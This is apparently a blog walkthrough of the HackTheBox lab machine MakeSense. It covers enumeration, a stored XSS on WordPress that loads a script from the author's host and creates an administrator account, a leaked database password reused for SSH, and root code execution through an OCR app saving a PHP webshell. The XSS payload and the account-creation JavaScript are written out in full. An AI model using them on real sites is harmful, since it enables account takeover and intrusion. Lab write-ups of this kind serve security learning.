---
title: "Hackthebox MakeSense Walkthrough"
description: "Hackthebox MakeSense Walkthrough"
date: 2026-12-25 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,MakeSense,Walkthrough,Linux]
image :
    path : /assets/img/makesense/banner.png
---

- MakeSense is a Linux Medium Level Machine . the web root is a WordPress site running on SQLite , and i abuse a stored XSS to force an admin browser to create a new administrator account , then ride that into PHP code execution as www-data . the wp-config.php leaks the walter password which is reused for SSH , giving me the user flag . for root there is an internal OCR app bound to localhost and running as root ; i draw a PHP webshell as an image , let Tesseract read it back , save the output as a .php file and hit it through the dev server to run commands as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

The nmap scan shows SSH , a filtered port 80 , and HTTPS on 443 that resolves to makesense.htb .

```
nmap -sC -sV -p- 10.129.3.20 --min-rate=5000
```

```
22/tcp   open     ssh         OpenSSH 9.6p1 Ubuntu
80/tcp   filtered http
443/tcp  open     ssl/http    Apache httpd 2.4.58 ((Ubuntu))
| ssl-cert: Subject: commonName=makesense.htb
8001/tcp filtered vcom-tunnel
```

![](/assets/img/makesense/20260710110518.png)

Directory brute forcing confirms this is WordPress , using the webagency theme .

```
feroxbuster --url https://makesense.htb --insecure
```

A wpscan enumerates the users , giving me admin , walter and jake .

```
wpscan --url https://makesense.htb/ --enumerate --disable-tls-checks
```

```
[+] admin
[+] walter
[+] jake
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

The site is vulnerable to a stored XSS that can be chained into creating an admin account . i host a small script that uses the logged in admin's session to add a new administrator , then trigger it by posting the payload .

```
curl -X POST -d "<script src='http://10.10.16.93:8000/script.js'></script>" https://makesense.htb/vulnerable-page-url
```

```js
u="/wp-admin/user-new.php";
jQuery.get(u,function(e){
jQuery.post(u,{
action:"createuser",
"_wpnonce_create-user":e.match(/_wpnonce_create-user" value="(.+?)"/)[1],
user_login:"foobar", email:"foo@bar.com", pass1:"foo", pass2:"foo", role:"administrator"
});
});
```

![](/assets/img/makesense/20260710113845.png)

When the admin browser hits the page my script fires and the new administrator appears .

![](/assets/img/makesense/20260710113924.png)

With admin access to WordPress i get PHP execution and land a shell as www-data . reading wp-config.php shows the site uses SQLite , and it leaves a database user and password behind .

```
cat /var/www/html/wp-config.php
```

```
define( 'DB_USER', 'walter' );
define( 'DB_PASSWORD', 'JbhHDAEgXvri3!' );
```

Those creds are reused for SSH , so i log in as walter and read the user flag .

```
ssh walter@makesense.htb
```

![](/assets/img/makesense/20260710114406.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

linpeas and pspy show a root cron repeatedly running `/root/.scripts/start_ocr4.sh` , which keeps a PHP dev server alive on `127.0.0.1:8001` as root .

```
root  1363  _ /bin/sh -c /root/.scripts/start_ocr4.sh
root  1373      _ php -S 127.0.0.1:8001 -t /root/ocr4/
```

The app is behind basic auth , but the walter creds work . it is an OCR canvas tool : you draw something , it runs Tesseract on the image , and it can save the recognised text to a file .

```
curl -u walter:JbhHDAEgXvri3! http://127.0.0.1:8001/
```

![](/assets/img/makesense/20260710120532.png)

The idea for root is to render a PHP webshell as text onto an image , let the OCR read it back , and save the output as `shell.php` in the app's saved directory . then i access that file through the root owned dev server to get command execution as root . i wrote a small helper that forwards 8001 over SSH , builds the image , submits it , and saves it with a .php extension .

```
python3 exploit.py 10.129.3.20
```

```
[+] OCR_ID acquired: ocr_6a50f0a7482986.66021373
[*] Attempting save as 'shell.php'...
[+] RCE CONFIRMED via 'shell.php' — id: uid=0(root) gid=0(root) groups=0(root)
```

With RCE as root i read the root flag .

```
shell$ cat /root/root.txt
```

![](/assets/img/makesense/20260710185650.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
